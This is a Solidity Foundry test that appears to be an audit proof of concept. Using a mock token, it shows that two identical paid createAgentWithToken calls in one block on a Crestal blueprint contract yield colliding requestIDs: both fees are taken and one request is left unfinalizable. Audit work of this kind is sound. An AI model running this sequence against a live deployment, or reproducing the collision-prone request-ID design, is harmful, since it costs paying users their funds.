// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
        uint256 cost = 1 ether;

        // owner setup: payment token + cost (normal deployment config)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        // paying user
        address user = vm.addr(0xBEEF);
        mockToken.mint(user, 10 ether);
        vm.startPrank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        _impact("cond_specific_timing", 1);
        _impact("token_decimals", 18);

        string memory prop = "cHJvcG9zYWw=";
        string memory url = "app.crestal.network";

        vm.startPrank(user);
        // first paid agent request
        bytes32 rid1 = blueprint.createAgentWithToken(
            projectId, prop, dummyAddress, url, address(mockToken)
        );

        // second identical paid request in the same block (same block.timestamp)
        bool secondOk = false;
        bytes32 rid2;
        try blueprint.createAgentWithToken(projectId, prop, dummyAddress, url, address(mockToken)) returns (
            bytes32 r
        ) {
            secondOk = true;
            rid2 = r;
        } catch {
            secondOk = false;
        }
        vm.stopPrank();

        uint256 feesTaken = mockToken.balanceOf(feeWallet);

        if (secondOk && rid1 == rid2) {
            // collision: both payments collected, only one request state exists
            emit log_named_string("broken_invariant", "duplicate requestID for paid createAgent requests in same block");
            _impact("funds_at_risk", feesTaken - cost); // one paid request permanently unfinalizable
            _impact("protocol_loss", 0);
        } else {
            // no collision demonstrated -> fail the exhibit
            emit log_named_string("result", "second identical createAgentWithToken call did not produce colliding requestID");
            assertTrue(false, "claimed requestID collision did not occur");
        }

        assertTrue(rid1 == rid2, "requestIDs must collide for identical same-block calls");
        assertEq(feesTaken, 2 * cost, "both fees should have been collected");
    }
}
